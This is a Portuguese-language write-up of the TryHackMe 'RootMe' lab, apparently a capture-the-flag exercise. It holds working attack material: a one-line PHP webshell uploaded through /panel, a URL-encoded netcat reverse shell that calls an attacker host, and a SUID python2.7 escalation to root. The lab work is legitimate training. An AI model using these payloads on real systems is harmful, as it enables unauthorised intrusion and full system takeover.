# RootMe — TryHackMe

- **Plataforma:** TryHackMe
- **Objetivo:** Obter acesso inicial, escalar privilégios até `root` e capturar as flags.
- **Data:** 05/11/2026 *(extraída do log do Nmap)*

---

## 1. Reconhecimento e Varredura

Comecei executando o `nmap`:

```bash
nmap -sSV 10.66.165.174
```

```text
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-05 06:48 -0500
Nmap scan report for 10.66.165.174
Host is up (0.16s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

## 2. Enumeração Web

Como a página principal não apresentava conteúdo relevante, executei o `dirsearch`:

```bash
dirsearch -e php,asp,aspx,pl,js,html,xml,txt,pdf,jpg,png -u http://10.66.165.174:80/ -w /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt -t 100 2>&1
```

Diretórios encontrados:

```text
301 - /uploads        -> http://10.66.165.174/uploads/
301 - /css            -> http://10.66.165.174/css/
301 - /js             -> http://10.66.165.174/js/
301 - /panel          -> http://10.66.165.174/panel/
403 - /server-status
```

Em `/panel/`, encontrei uma funcionalidade de upload de arquivos.

## 3. Exploração (Webshell → Reverse Shell)

Enviei um arquivo PHP simples de execução de comandos:

```php
<?php system($_REQUEST['cmd']); ?>
```

A partir da *webshell* em `/uploads/`, enviei o seguinte payload URL-encoded para abrir uma *reverse shell*:

```text
%72%6d%20%2f%74%6d%70%2f%66%3b%6d%6b%66%69%66%6f%20%2f%74%6d%70%2f%66%3b%63%61%74%20%2f%74%6d%70%2f%66%7c%2f%62%69%6e%2f%73%68%20%2d%69%20%32%3e%26%31%7c%6e%63%20%31%39%32%2e%31%36%38%2e%31%34%32%2e%31%39%34%20%32%37%32%37%20%3e%2f%74%6d%70%2f%66
```

*(Decodificado: `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.142.194 2727 >/tmp/f`.)*

Com acesso à shell (`www-data`), localizei e li a flag de usuário:

```bash
find / -name user.txt 2>/dev/null
# /var/www/user.txt
```

- **Flag de usuário:** `<FLAG_REDACTED>`

## 4. Escalação de Privilégios

Procurei por arquivos com bit **SUID**:

```bash
find / -perm -4000 2>/dev/null
```

Encontrei o binário `/usr/bin/python2.7` com bit SUID habilitado. Executei o bypass via Python para obter uma shell privilegiada:

```bash
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

Confirmado `whoami` como `root`, capturei a última flag em `/root/root.txt`:

- **Flag de root:** `<FLAG_REDACTED>`
